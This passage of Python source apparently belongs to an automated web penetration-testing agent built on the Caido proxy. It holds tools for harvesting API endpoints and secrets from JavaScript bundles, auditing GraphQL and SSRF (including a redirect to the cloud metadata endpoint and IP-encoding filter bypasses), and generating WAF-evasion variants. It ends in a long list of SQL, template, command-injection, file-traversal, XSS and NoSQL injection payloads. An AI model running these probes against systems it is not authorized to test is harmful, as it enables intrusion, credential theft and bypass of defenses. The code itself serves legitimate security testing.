                scanned_count += 1
                all_endpoints.update(eps)
                for det in ep_details:
                    if len(all_endpoint_details) < 100 and not any(
                        d.get("endpoint") == det.get("endpoint")
                        and d.get("method") == det.get("method")
                        for d in all_endpoint_details
                    ):
                        all_endpoint_details.append(det)
                all_params.update(params)
                all_graphql_ops.update(ops)
                for s in secrets:
                    if len(all_secrets) < 20 and not any(
                        x.get("masked_preview") == s.get("masked_preview") for x in all_secrets
                    ):
                        all_secrets.append(s)
                for ds in dom_sinks:
                    if len(all_dom_sinks) < 20 and not any(
                        x.get("snippet") == ds.get("snippet") for x in all_dom_sinks
                    ):
                        all_dom_sinks.append(ds)
                for pm in pm_handlers:
                    if len(all_pm_handlers) < 20 and not any(
                        x.get("snippet") == pm.get("snippet") for x in all_pm_handlers
                    ):
                        all_pm_handlers.append(pm)

        # Proactively fetch unvisited high-value chunks from Next.js build manifests
        fetched_chunks_count = 0
        for chunk_url in list(all_unvisited_chunks)[:10]:
            if not chunk_url.startswith(("http://", "https://")):
                continue
            try:
                from metis.tools.proxy.source_maps import _fetch_url_via_caido  # noqa: PLC0415

                chunk_body = await _fetch_url_via_caido(caido_client, chunk_url)
                if chunk_body and len(chunk_body.strip()) > 20:
                    fetched_chunks_count += 1
                    c_eps = set(_scan_js_endpoints(chunk_body, inferred_base))
                    _record_manifest_shadow_primitives(list(c_eps), chunk_url)
                    all_endpoints.update(c_eps)
                    for det in _scan_js_endpoint_details(chunk_body, inferred_base):
                        if len(all_endpoint_details) < 100 and not any(
                            d.get("endpoint") == det.get("endpoint")
                            and d.get("method") == det.get("method")
                            for d in all_endpoint_details
                        ):
                            all_endpoint_details.append(det)
                    all_params.update(_scan_js_params(chunk_body))
                    all_graphql_ops.update(_scan_js_graphql_ops(chunk_body))
                    for s in _scan_js_secrets(chunk_body):
                        if len(all_secrets) < 20 and not any(
                            x.get("masked_preview") == s.get("masked_preview") for x in all_secrets
                        ):
                            all_secrets.append(s)
            except Exception:  # noqa: BLE001
                logger.debug("Proactive chunk fetch note for %s", chunk_url, exc_info=True)

        sorted_endpoints = sorted(all_endpoints)
        sorted_gql = sorted(all_graphql_ops)
        categorized_endpoints = _categorize_endpoints(sorted_endpoints)
        categorized_params = _categorize_params(sorted(all_params))
        workflow_clusters = group_endpoints_into_workflow_clusters(
            endpoints=sorted_endpoints,
            graphql_ops=sorted_gql,
            dom_sinks=all_dom_sinks,
            pm_handlers=all_pm_handlers,
        )

        return {
            "success": True,
            "total_js_files_scanned": scanned_count,
            "total_endpoints_discovered": len(sorted_endpoints),
            "endpoint_details": all_endpoint_details[:100],
            "workflow_clusters": workflow_clusters,
            "high_impact_endpoints": categorized_endpoints["high_impact_candidates"][:50],
            "data_mutation_candidates": categorized_endpoints["data_mutation_candidates"][:50],
            "export_and_file_candidates": (
                categorized_endpoints["export_and_file_candidates"][:25]
            ),
            "graphql_operations": sorted_gql[:50],
            "sensitive_parameters": categorized_params["sensitive_parameters"][:50],
            "potential_secrets": all_secrets,
            "dom_xss_sinks": all_dom_sinks,
            "postmessage_handlers": all_pm_handlers,
            "source_maps_harvested": harvested_maps_count,
            "proactive_chunks_fetched": fetched_chunks_count,
            "next_steps": (
                "Dispatch focused solver subagents by 'workflow_clusters' priority order "
                "(instead of per-subdomain). Pass high_impact_endpoints and data_mutation_candidates "
                "to 'seed_principal_workflow_traffic' and 'audit_access_matrix' for BOLA/IDOR auditing."
            ),
        }

    try:
        res = await _call(client, _do_discover)
    except Exception as exc:  # noqa: BLE001
        return _err("discover_api_surface", exc)

    return json.dumps(res, ensure_ascii=False, default=str)


def _evaluate_graphql_findings(
    unbound: list[dict[str, Any]],
    alias_mux: bool,
    array_batch: bool,
    intro: bool,
    type_count: int,
) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if unbound:
        findings.append(
            {
                "severity": "high",
                "title": "GraphQL Unbound Root Field Authorization Bypass",
                "description": (
                    f"Unbound root queries ({[r['field'] for r in unbound]}) "
                    "returned data directly without enforcing tenant or site boundaries."
                ),
            }
        )
    if alias_mux:
        findings.append(
            {
                "severity": "medium",
                "title": "GraphQL Alias Multiplexing / Batching Query Amplification",
                "description": (
                    "The GraphQL gateway accepts unbounded alias multiplexing, allowing "
                    "attackers to batch brute-force or authorization probes in single requests."
                ),
            }
        )
    if array_batch:
        findings.append(
            {
                "severity": "medium",
                "title": "GraphQL JSON Array Batching Enabled",
                "description": (
                    "Multiple distinct GraphQL operations can be submitted as an array, "
                    "bypassing rate limiters and WAF per-request rules."
                ),
            }
        )
    if intro:
        findings.append(
            {
                "severity": "low",
                "title": "GraphQL Schema Introspection Enabled in Production",
                "description": (
                    f"Schema introspection is enabled, exposing {type_count} types."
                ),
            }
        )
    return findings


async def _send_graphql_query(
    caido_client: Client,
    endpoint_url: str,
    headers: dict[str, str],
    payload: dict[str, Any] | list[Any],
) -> tuple[int, str, Any, dict[str, str]]:
    body_str = json.dumps(payload)
    conn, raw_bytes = caido_api.build_raw_request(
        method="POST",
        url=endpoint_url,
        headers=headers,
        body=body_str,
    )
    replay_res = await caido_api.replay_send_raw(caido_client, raw=raw_bytes, connection=conn)
    parsed = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
    st = int(parsed.get("status_code") or 0)
    b = str(parsed.get("body") or "")
    rh = {str(k).lower(): str(v) for k, v in (parsed.get("headers") or {}).items()}
    pj: Any = None
    try:
        pj = json.loads(b)
    except (json.JSONDecodeError, TypeError, ValueError):
        pj = None
    return st, b, pj, rh


async def _probe_unbound_roots(
    caido_client: Client,
    endpoint_url: str,
    headers: dict[str, str],
) -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    accessible: list[dict[str, Any]] = []
    gated: list[dict[str, Any]] = []
    for field_name, q_str in _STANDARD_ROOT_PROBES:
        st, _, pj, _ = await _send_graphql_query(
            caido_client, endpoint_url, headers, {"query": q_str}
        )
        if st == 200 and isinstance(pj, dict):
            data_dict = pj.get("data")
            errors = pj.get("errors")
            if isinstance(data_dict, dict) and data_dict.get(field_name) is not None:
                accessible.append(
                    {
                        "field": field_name,
                        "status": "data_returned",
                        "sample": str(data_dict.get(field_name))[:120],
                    }
                )
            elif errors and isinstance(errors, list):
                err_text = json.dumps(errors).lower()
                if not any(
                    sub in err_text
                    for sub in ("cannot query field", "does not exist", "unknown field")
                ):
                    msg = (
                        errors[0].get("message")
                        if isinstance(errors[0], dict)
                        else str(errors[0])
                    )
                    gated.append(
                        {
                            "field": field_name,
                            "status": "schema_field_gated",
                            "message": str(msg)[:100],
                        }
                    )
    return accessible, gated


@function_tool(timeout=120)
async def audit_graphql_surface(
    ctx: RunContextWrapper,
    endpoint_url: str,
    request_id: str | None = None,
    test_alias_multiplexing: bool = True,
    test_batching: bool = True,
) -> str:
    """Audit a GraphQL endpoint for introspection, unbound roots, alias multiplexing, and batching.

    Tests GraphQL security posture and identifies tenancy/authorization bypass vectors:
    1. Schema Introspection & Field Suggestions: Tests if __schema or suggestions leak schema.
    2. Unbound Root Discovery: Probes root fields outside tenant chokepoints (e.g. 'me', 'viewer',
       'users', 'invitations', 'organizations', 'account', 'systemStatus').
    3. Alias Multiplexing: Tests if multiple aliased operations in one document are permitted
       (bypassing query limits or enabling batch brute-force/BOLA).
    4. JSON Array Batching: Tests if '[{query: ...}, {query: ...}]' array batching is enabled.

    Args:
        endpoint_url: Full URL of the GraphQL endpoint (e.g. "https://target.com/graphql").
        request_id: Optional ID of a captured Caido request to inherit headers/cookies.
        test_alias_multiplexing: Whether to test alias multiplexing query limits (default True).
        test_batching: Whether to test JSON array query batching (default True).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()

    async def _do_audit(caido_client: Client) -> dict[str, Any]:
        base_headers: dict[str, str] = {
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
        }

        if request_id:
            orig = await caido_api.get_request_with_client(
                caido_client, request_id, part="request"
            )
            if orig is not None and getattr(orig.request, "raw", None) is not None:
                parsed_req = caido_api.parse_raw_request(
                    orig.request.raw.decode("utf-8", errors="replace")
                )
                base_headers.update(
                    {
                        hk: hv
                        for hk, hv in (parsed_req.get("headers") or {}).items()
                        if hk.lower() not in ("content-length", "host")
                    }
                )

        # 1. Introspection test
        intro_query = {
            "query": (
                "query IntrospectSchema { __schema { queryType { name } mutationType { name } "
                "types { name kind } } }"
            )
        }
        st_intro, _, pj_intro, _ = await _send_graphql_query(
            caido_client, endpoint_url, base_headers, intro_query
        )
        introspection_enabled = False
        type_count = 0
        if (
            st_intro == 200
            and isinstance(pj_intro, dict)
            and "__schema" in pj_intro.get("data", {})
        ):
            introspection_enabled = True
            type_count = len(pj_intro["data"]["__schema"].get("types") or [])

        # 2. Field suggestions leak test
        leak_query = {"query": "query ProbeSuggestionLeak { __schema_leak_probe_metis }"}
        _, body_leak, _, _ = await _send_graphql_query(
            caido_client, endpoint_url, base_headers, leak_query
        )
        field_suggestions_enabled = (
            "did you mean" in body_leak.lower() or "suggestion" in body_leak.lower()
        )

        # 3. Unbound root fields test
        unbound_roots, gated_roots = await _probe_unbound_roots(
            caido_client, endpoint_url, base_headers
        )

        # 4. Alias Multiplexing test
        alias_multiplexing_supported = False
        if test_alias_multiplexing:
            alias_query = {
                "query": (
                    "query TestAliasMultiplex { a1: __typename a2: __typename a3: __typename "
                    "a4: __typename a5: __typename a6: __typename a7: __typename a8: __typename "
                    "a9: __typename a10: __typename }"
                )
            }
            st_alias, _, pj_alias, _ = await _send_graphql_query(
                caido_client, endpoint_url, base_headers, alias_query
            )
            if (
                st_alias == 200
                and isinstance(pj_alias, dict)
                and isinstance(pj_alias.get("data"), dict)
            ):
                d = pj_alias["data"]
                if all(f"a{i}" in d for i in range(1, 11)):
                    alias_multiplexing_supported = True

        # 5. JSON Array Batching test
        array_batching_supported = False
        if test_batching:
            batch_payload = [
                {"query": "query Batch1 { __typename }"},
                {"query": "query Batch2 { __typename }"},
            ]
            st_batch, _, pj_batch, _ = await _send_graphql_query(
                caido_client, endpoint_url, base_headers, batch_payload
            )
            if st_batch == 200 and isinstance(pj_batch, list) and len(pj_batch) == 2:
                array_batching_supported = True

        findings = _evaluate_graphql_findings(
            unbound_roots,
            alias_multiplexing_supported,
            array_batching_supported,
            introspection_enabled,
            type_count,
        )

        return {
            "success": True,
            "endpoint_url": endpoint_url,
            "introspection_enabled": introspection_enabled,
            "total_schema_types": type_count if introspection_enabled else None,
            "field_suggestions_enabled": field_suggestions_enabled,
            "alias_multiplexing_supported": alias_multiplexing_supported,
            "array_batching_supported": array_batching_supported,
            "accessible_unbound_roots": unbound_roots,
            "gated_root_fields_detected": gated_roots,
            "findings_indicators": findings,
            "summary": (
                f"GraphQL audit completed for {endpoint_url}: "
                f"Introspection={introspection_enabled}, "
                f"AliasMultiplexing={alias_multiplexing_supported}, "
                f"ArrayBatching={array_batching_supported}, "
                f"UnboundRootsFound={len(unbound_roots)}."
            ),
        }

    try:
        res = await _call(client, _do_audit)
    except Exception as exc:  # noqa: BLE001
        return _err("audit_graphql_surface", exc)

    return json.dumps(res, ensure_ascii=False, default=str)


def _evaluate_ssrf_findings(
    param_name: str,
    direct_cb: bool,
    redir_followed: bool,
    filter_bypass: bool,
    client_fp: str | None,
) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    if direct_cb and redir_followed:
        findings.append(
            {
                "severity": "critical",
                "title": (
                    "SSRF via HTTP 302 Redirect Following to Cloud Metadata / Internal Hosts"
                ),
                "description": (
                    f"Parameter '{param_name}' fetches external URLs and follows "
                    "HTTP 302 redirects into internal destinations (http://169.254.169.254/). "
                    "In cloud environments, this allows IAM credential theft."
                ),
                "client_library": client_fp,
            }
        )
    elif direct_cb:
        findings.append(
            {
                "severity": "high" if filter_bypass else "medium",
                "title": "Out-of-Band SSRF / Webhook Callback Dereferencing",
                "description": (
                    f"Parameter '{param_name}' reliably triggers outbound HTTP requests "
                    f"to external servers. Client library: {client_fp or 'unknown'}."
                ),
                "filter_bypass_detected": filter_bypass,
            }
        )
    elif filter_bypass:
        findings.append(
            {
                "severity": "medium",
                "title": "SSRF Input Validation Filter Bypass",
                "description": (
                    f"Parameter '{param_name}' blocks standard 127.0.0.1 but accepts "
                    "alternate IP notations (decimal/hex/nip.io wildcard)."
                ),
            }
        )
    return findings


async def _execute_ip_bypass_probes(
    replay_fn: Any,
) -> tuple[list[dict[str, Any]], bool]:
    bypass_probes = (
        ("ip_standard_localhost", "http://127.0.0.1/"),
        ("ip_decimal_notation", "http://2130706433/"),
        ("ip_hex_notation", "http://0x7f000001/"),
        ("dns_wildcard_nip", "http://127.0.0.1.nip.io/"),
        ("ipv6_mapped_ipv4", "http://[::ffff:127.0.0.1]/"),
    )
    bypass_results: list[dict[str, Any]] = []
    filter_bypass_detected = False
    base_error_status = 0

    for probe_label, probe_url in bypass_probes:
        res_probe = await replay_fn(probe_url)
        st = res_probe["status_code"]
        b_sample = res_probe["body"][:120]
        if probe_label == "ip_standard_localhost":
            base_error_status = st
        elif base_error_status in (400, 403, 422) and st in (200, 201, 202, 502, 504):
            filter_bypass_detected = True

        bypass_results.append(
            {
                "probe": probe_label,
                "target_url": probe_url,
                "status_code": st,
                "response_preview": b_sample,
            }
        )
    return bypass_results, filter_bypass_detected


async def _probe_oob_callbacks(
    direct_route: dict[str, Any],
    redir_route: dict[str, Any],
    replay_fn: Any,
) -> tuple[bool, bool, str | None]:
    direct_callback_received = False
    client_fingerprint: str | None = None
    direct_tok = direct_route["correlation_token"]
    redir_tok = redir_route["correlation_token"]

    direct_url = (
        direct_route.get("tokenized_docker_gateway_url")
        or direct_route["tokenized_callback_url"]
    )
    await replay_fn(direct_url)
    await asyncio.sleep(0.5)
    hits_direct = get_recorded_hits(token_filter=direct_tok)
    if not hits_direct:
        await replay_fn(direct_route["tokenized_callback_url"])
        await asyncio.sleep(0.5)
        hits_direct = get_recorded_hits(token_filter=direct_tok)

    if hits_direct:
        direct_callback_received = True
        hdrs = hits_direct[0].get("headers") or {}
        for hk, hv in hdrs.items():
            if hk.lower() == "user-agent":
                client_fingerprint = str(hv)
                break

    redirect_followed = False
    redir_url = (
        redir_route.get("tokenized_docker_gateway_url")
        or redir_route["tokenized_callback_url"]
    )
    await replay_fn(redir_url)
    await asyncio.sleep(0.5)
    hits_redir = get_recorded_hits(token_filter=redir_tok)
    if not hits_redir:
        await replay_fn(redir_route["tokenized_callback_url"])
        await asyncio.sleep(0.5)
        hits_redir = get_recorded_hits(token_filter=redir_tok)

    if hits_redir:
        redirect_followed = True

    return direct_callback_received, redirect_followed, client_fingerprint


@function_tool(timeout=120)
async def audit_ssrf_boundary(
    ctx: RunContextWrapper,
    request_id: str,
    url_parameter_name: str,
    parameter_location: str = "auto",
) -> str:
    """Audit an endpoint accepting URLs or webhooks for SSRF, redirect bypasses, and DNS rebinding.

    Validates whether an input parameter accepting external URLs is vulnerable to SSRF
    by systematically testing defense layers:
    1. Direct OOB Callback: Probes if the backend sends HTTP requests to external URLs.
    2. HTTP 302 Redirect Following: Probes if the backend follows redirects from an external URL
       to private IP destinations (e.g. 169.254.169.254 or 127.0.0.1).
    3. Alternative IP Encodings: Probes decimal (http://2130706433), hex (http://0x7f000001),
       and DNS rebinding domains.
    4. HTTP Client Fingerprinting: Correlates incoming OOB callback headers/User-Agent to identify
       the underlying client library (e.g. curl, python-requests, axios, urllib).

    Args:
        request_id: ID of the baseline request in Caido that accepts a URL/webhook parameter.
        url_parameter_name: Name of the URL or webhook parameter (e.g. 'webhook_url', 'url').
        parameter_location: Location of the parameter: "auto", "json", "body", or "query".
    """
    client = await _ctx_client(ctx)
    if client is None:
        return _no_client()

    async def _do_ssrf_audit(caido_client: Client) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None

        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        full_url = caido_api.full_url_from_components(orig.request, components, {})

        # 1. Register Direct OOB Route and 302 Redirect Route
        direct_tok = f"ssrf-direct-{secrets.token_hex(4)}"
        direct_route = await register_callback_route(
            path=f"/{direct_tok}",
            response_body="METIS_SSRF_PROBE_OK",
            status_code=200,
            correlation_token=direct_tok,
        )

        redir_tok = f"ssrf-redir-{secrets.token_hex(4)}"
        redir_route = await register_callback_route(
            path=f"/{redir_tok}",
            response_body="",
            status_code=302,
            redirect_location="http://169.254.169.254/latest/meta-data/",
            correlation_token=redir_tok,
        )

        async def _replay_with_param(param_val: str) -> dict[str, Any]:
            mods: dict[str, Any] = {}
            if parameter_location == "body":
                mods["params"] = {url_parameter_name: param_val}
                mods["transmute_zone"] = "form"
            elif parameter_location == "json":
                mods["params"] = {url_parameter_name: param_val}
                mods["transmute_zone"] = "json"
            else:
                mods["params"] = {url_parameter_name: param_val}

            modified = caido_api.apply_modifications(components, mods, full_url)
            conn, raw_bytes = caido_api.build_raw_request(
                method=modified["method"],
                url=modified["url"],
                headers=modified["headers"],
                body=modified["body"],
            )
            replay_res = await caido_api.replay_send_raw(
                caido_client, raw=raw_bytes, connection=conn
            )
            parsed_resp = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
            return {
                "status_code": int(parsed_resp.get("status_code") or 0),
                "body": str(parsed_resp.get("body") or ""),
                "request_id": replay_res.get("request_id"),
            }

        # 2. Probe Direct & 302 Redirect Callbacks
        (
            direct_callback_received,
            redirect_followed,
            client_fingerprint,
        ) = await _probe_oob_callbacks(direct_route, redir_route, _replay_with_param)

        # 3. Probe IP Obfuscation / Input Validation Bypass
        bypass_results, filter_bypass_detected = await _execute_ip_bypass_probes(
            _replay_with_param
        )

        # 4. Extract diagnostic rejection cues and baseline context
        orig_param_val = ""
        if components.get("query"):
            q_dict = urllib.parse.parse_qs(components["query"], keep_blank_values=True)
            if url_parameter_name in q_dict:
                orig_param_val = q_dict[url_parameter_name][0]
        if not orig_param_val and components.get("body"):
            try:
                j_obj = json.loads(components["body"])
                if isinstance(j_obj, dict) and url_parameter_name in j_obj:
                    orig_param_val = str(j_obj[url_parameter_name])
            except (json.JSONDecodeError, ValueError, TypeError):
                pass
            if not orig_param_val:
                b_dict = urllib.parse.parse_qs(components["body"], keep_blank_values=True)
                if url_parameter_name in b_dict:
                    orig_param_val = b_dict[url_parameter_name][0]

        req_host = ""
        for hk, hv in (components.get("headers") or {}).items():
            if hk.lower() == "host":
                req_host = str(hv).split(":")[0]
                break

        server_rejection_diagnostic: dict[str, Any] | None = None
        if not filter_bypass_detected and bypass_results:
            first_err = bypass_results[0]
            err_st = first_err.get("status_code", 0)
            if err_st in (400, 403, 422):
                server_rejection_diagnostic = {
                    "input_filter_active": True,
                    "rejection_status_code": err_st,
                    "rejection_response_snippet": first_err.get("response_preview", ""),
                    "diagnostic_guidance": (
                        f"Target rejected direct localhost probe with HTTP {err_st}. "
                        "This indicates active domain allowlist or input validation. "
                        "Evaluate parser differentials (userinfo delimiters '@', fragments '#', "
                        "path normalization, or cross-endpoint redirect relaying) against the baseline expected domain."
                    ),
                }

        exposed_actions: list[str] = []
        for pr in bypass_results:
            b_txt = pr.get("response_preview") or ""
            for m in re.finditer(r'(?:href|action)=["\'](/[^"\'\s>]+)["\']', b_txt, re.IGNORECASE):
                act = m.group(1)
                if (
                    not act.endswith((".css", ".js", ".png", ".jpg", ".svg", ".ico"))
                    and act not in exposed_actions
                ):
                    exposed_actions.append(act)

        # Autonomously register the discovered SSRF sink on the shared blackboard
        add_primitive(
            primitive_type="ssrf_sink",
            value=url_parameter_name,
            source_surface=full_url,
            description=f"Endpoint accepts URL parameter '{url_parameter_name}' (location: {parameter_location})",
            http_exchange_id=request_id,
        )

        # 5. Risk Assessment
        findings = _evaluate_ssrf_findings(
            url_parameter_name,
            direct_callback_received,
            redirect_followed,
            filter_bypass_detected,
            client_fingerprint,
        )

        return {
            "success": True,
            "url_parameter": url_parameter_name,
            "baseline_parameter_value": orig_param_val or None,
            "baseline_host": req_host or None,
            "direct_callback_received": direct_callback_received,
            "redirect_followed": redirect_followed,
            "client_user_agent": client_fingerprint,
            "filter_bypass_detected": filter_bypass_detected,
            "ip_obfuscation_probes": bypass_results,
            "server_rejection_diagnostic": server_rejection_diagnostic,
            "exposed_internal_actions": exposed_actions if exposed_actions else None,
            "findings_indicators": findings,
            "summary": (
                f"SSRF audit completed for '{url_parameter_name}': "
                f"DirectCallback={direct_callback_received}, "
                f"RedirectFollowed={redirect_followed}, "
                f"FilterBypassDetected={filter_bypass_detected}, "
                f"Client='{client_fingerprint or 'none'}'."
            ),
        }

    try:
        res = await _call(client, _do_ssrf_audit)
    except Exception as exc:  # noqa: BLE001
        return _err("audit_ssrf_boundary", exc)

    if res is None:
        return json.dumps(
            {"success": False, "error": f"Request {request_id} not found"},
            ensure_ascii=False,
            default=str,
        )
    return json.dumps(res, ensure_ascii=False, default=str)


@function_tool(strict_mode=False)
def generate_waf_evasion_variants(
    payload: str,
    vulnerability_type: str = "sqli",
    target_waf: str | None = None,
) -> str:
    """Generate high-probability WAF evasion payload variants using encoding and syntax.

    Transforms blocked security test payloads using real-world WAF evasion methods
    (comment slicing, double-URL encoding, alternate syntax, decimal/hex IPs,
    IFS substitutions, event handlers without script tags).

    Args:
        payload: The original payload string that was blocked or needs evasion variants.
        vulnerability_type: Type of vulnerability (e.g. ``sqli``, ``rce``, ``ssrf``,
            ``xss``, ``path_traversal``).
        target_waf: Optional detected WAF provider name (e.g. ``Cloudflare``, ``AWS WAF``,
            ``Akamai``) to prioritize specific evasion techniques.
    """
    variants = evasion.generate_variants(
        payload=payload,
        vulnerability_type=vulnerability_type,
        target_waf=target_waf,
    )
    return json.dumps(
        {
            "success": True,
            "vulnerability_type": vulnerability_type,
            "original_payload": payload,
            "total_variants": len(variants),
            "variants": variants,
        },
        ensure_ascii=False,
        default=str,
    )
_FUZZ_PROBES: tuple[dict[str, Any], ...] = (
    # SQL Injection probes
    {"vulnerability": "sqli", "payload": "'", "desc": "Single quote syntax error probe"},
    {"vulnerability": "sqli", "payload": '"', "desc": "Double quote syntax error probe"},
    {"vulnerability": "sqli", "payload": "1' AND '1'='1", "desc": "Boolean-true SQLi condition"},
    {"vulnerability": "sqli", "payload": "1' AND '1'='2", "desc": "Boolean-false SQLi condition"},
    {"vulnerability": "sqli", "payload": "1 AND 1=1", "desc": "Numeric boolean-true SQLi"},
    {"vulnerability": "sqli", "payload": "1 AND 1=2", "desc": "Numeric boolean-false SQLi"},
    {"vulnerability": "sqli", "payload": "1' UNION SELECT NULL--", "desc": "Union SQLi probe"},
    # SSTI (Server-Side Template Injection) probes
    {"vulnerability": "ssti", "payload": "{{77*88}}", "desc": "Jinja2/Twig/Nunjucks math (6776)"},
    {"vulnerability": "ssti", "payload": "${77*88}", "desc": "Mako/EL/Freemarker math (6776)"},
    {"vulnerability": "ssti", "payload": "#{77*88}", "desc": "Ruby/SpEL math probe (6776)"},
    {"vulnerability": "ssti", "payload": "<%= 77*88 %>", "desc": "ERB/EJS template probe (6776)"},
    # Command Injection / RCE probes
    {"vulnerability": "cmd_injection", "payload": ";echo metis_probe_8472;", "desc": "Semicolon"},
    {"vulnerability": "cmd_injection", "payload": "|echo metis_probe_8472", "desc": "Pipe"},
    {"vulnerability": "cmd_injection", "payload": "`echo metis_probe_8472`", "desc": "Backtick"},
    {"vulnerability": "cmd_injection", "payload": "$(echo metis_probe_8472)", "desc": "Subshell"},
    # Path Traversal / LFI probes
    {"vulnerability": "lfi", "payload": "../../../../../../../../etc/passwd", "desc": "Passwd LFI"},
    {"vulnerability": "lfi", "payload": "....//....//....//....//etc/passwd", "desc": "Nested LFI"},
    {"vulnerability": "lfi", "payload": "..\\..\\..\\..\\windows\\win.ini", "desc": "Win.ini LFI"},
    # XSS context break
    {"vulnerability": "xss", "payload": "'\"><metis_xss_probe>", "desc": "Context-breaking tag"},
    {
        "vulnerability": "xss",
        "payload": '"><svg/onload=metis_xss_probe>',
        "desc": "SVG onload probe",
    },
    # WAF-evading SQLi arithmetic & string concat probes
    {"vulnerability": "sqli", "payload": "1' AND 2>1-- -", "desc": "WAF-evading boolean SQLi"},
    {"vulnerability": "sqli", "payload": "' || '' || '", "desc": "SQL string concat probe"},
    # Time-based Blind SQL Injection probes (multi-dialect)
    {
        "vulnerability": "sqli",
        "payload": "1' AND (SELECT 1 FROM (SELECT(PG_SLEEP(5)))a)--",
        "desc": "PostgreSQL time-based blind sleep probe (5s)",
        "delay_seconds": 5,
    },
    {
        "vulnerability": "sqli",
        "payload": "1' AND SLEEP(5)-- -",
        "desc": "MySQL/MariaDB time-based blind sleep probe (5s)",
        "delay_seconds": 5,
    },
    {
        "vulnerability": "sqli",
        "payload": "1';WAITFOR DELAY '0:0:5'--",
        "desc": "MSSQL time-based blind delay probe (5s)",
        "delay_seconds": 5,
    },
    {
        "vulnerability": "sqli",
        "payload": "1 AND SLEEP(5)",
        "desc": "Numeric time-based blind sleep probe (5s)",
        "delay_seconds": 5,
    },
    # Additional polymorphic SSTI probes
    {"vulnerability": "ssti", "payload": "{{7*7}}", "desc": "Jinja2/Twig math 7*7 (49)"},
    {"vulnerability": "ssti", "payload": "${7*7}", "desc": "EL/Freemarker math 7*7 (49)"},
    {"vulnerability": "ssti", "payload": "{{1337*2}}", "desc": "SSTI math probe (2674)"},
    # WAF-evading Command Injection probes
    {
        "vulnerability": "cmd_injection",
        "payload": "||echo${IFS}metis_probe_8472",
        "desc": "IFS space bypass",
    },
    {
        "vulnerability": "cmd_injection",
        "payload": "%0aecho metis_probe_8472%0a",
        "desc": "Newline separator",
    },
    # Out-of-the-Box RCE Probes (Arithmetic subshell, CLI argument injection, brace expansion)
    {
        "vulnerability": "cmd_injection",
        "payload": "$(echo $((7919*8191)))",
        "desc": "Subshell arithmetic evaluation (64864529)",
    },
    {
        "vulnerability": "cmd_injection",
        "payload": "`expr 7919 \\* 8191`",
        "desc": "Backtick expr evaluation (64864529)",
    },
    {
        "vulnerability": "cmd_injection",
        "payload": "{echo,metis_probe_8472}",
        "desc": "Brace expansion space bypass",
    },
    {
        "vulnerability": "cmd_injection",
        "payload": "--help",
        "desc": "CLI argument injection probe",
    },
    {
        "vulnerability": "cmd_injection",
        "payload": "--version",
        "desc": "CLI argument version probe",
    },
    # Time-based Blind Command Injection probes
    {
        "vulnerability": "cmd_injection",
        "payload": ";sleep 5;",
        "desc": "Semicolon time-based blind sleep probe (5s)",
        "delay_seconds": 5,
    },
    {
        "vulnerability": "cmd_injection",
        "payload": "|sleep 5",
        "desc": "Pipe time-based blind sleep probe (5s)",
        "delay_seconds": 5,
    },
    {
        "vulnerability": "cmd_injection",
        "payload": "$(sleep 5)",
        "desc": "Subshell time-based blind sleep probe (5s)",
        "delay_seconds": 5,
    },
    {
        "vulnerability": "cmd_injection",
        "payload": "%0asleep 5%0a",
        "desc": "Newline time-based blind sleep probe (5s)",
        "delay_seconds": 5,
    },
    # Out-of-the-Box XSS Probes (Attribute breakouts, JS strings, Prototype pollution, mXSS)
    {
        "vulnerability": "xss",
        "payload": '" autofocus onfocus=metis_xss_probe x="',
        "desc": "Double quote attribute breakout",
    },
    {
        "vulnerability": "xss",
        "payload": "' autofocus onfocus=metis_xss_probe x='",
        "desc": "Single quote attribute breakout",
    },
    {
        "vulnerability": "xss",
        "payload": "'-metis_xss_probe-'",
        "desc": "JS string expression breakout",
    },
    {
        "vulnerability": "xss",
        "payload": "__proto__[metis_polluted]=metis_pp_val",
        "desc": "Client prototype pollution probe",
    },
    {
        "vulnerability": "xss",
        "payload": "<svg><script>metis_xss_probe</script></svg>",
        "desc": "SVG script tag probe",
    },
    # URL-encoded LFI traversal probes
    {
        "vulnerability": "lfi",
        "payload": "..%2f..%2f..%2f..%2fetc/passwd",
        "desc": "Encoded slash LFI",
    },
    {
        "vulnerability": "lfi",
        "payload": "....//....//....//windows/win.ini",
        "desc": "Nested win.ini LFI",
    },
    # SSRF (Server-Side Request Forgery) probes
    {
        "vulnerability": "ssrf",
        "payload": "http://127.0.0.1:80/",
        "desc": "Loopback HTTP probe",
    },
    {
        "vulnerability": "ssrf",
        "payload": "http://169.254.169.254/latest/meta-data/",
        "desc": "AWS IMDSv1 metadata probe",
    },
    {
        "vulnerability": "ssrf",
        "payload": "http://2130706433/",
        "desc": "Decimal loopback notation probe",
    },
    {
        "vulnerability": "ssrf",
        "payload": "http://0.0.0.0:80/",
        "desc": "Zero loopback probe",
    },
    {
        "vulnerability": "ssrf",
        "payload": "http://[::1]/",
        "desc": "IPv6 loopback probe",
    },
    # Open Redirect probes
    {
        "vulnerability": "open_redirect",
        "payload": "https://metis-oast-canary.example.com",
        "desc": "HTTPS canary redirect probe",
    },
    {
        "vulnerability": "open_redirect",
        "payload": "//metis-oast-canary.example.com",
        "desc": "Protocol-relative redirect probe",
    },
    {
        "vulnerability": "open_redirect",
        "payload": "/\\metis-oast-canary.example.com",
        "desc": "Backslash prefix redirect probe",
    },
    # NoSQL Injection probes
    {
        "vulnerability": "nosql",
        "payload": '{"$gt": ""}',
        "desc": "MongoDB $gt string probe",
    },
    {
        "vulnerability": "nosql",
        "payload": '{"$ne": "__nonexistent__"}',
        "desc": "MongoDB $ne operator probe",
    },
    {
        "vulnerability": "nosql",
        "payload": "admin' || '1'=='1",
        "desc": "NoSQL string evaluation tautology",
    },
)


def _detect_ssrf_anomalies(
    payload_str: str,
    p_body: str,
    base_body: str,
    item: dict[str, Any],
    diff: dict[str, Any],
) -> list[dict[str, Any]]:
    anomalies: list[dict[str, Any]] = []
    lower_body = p_body.lower()
    base_lower = base_body.lower()
    ssrf_sigs = (
        ("ami-id", "AWS EC2 instance metadata (ami-id) disclosed"),
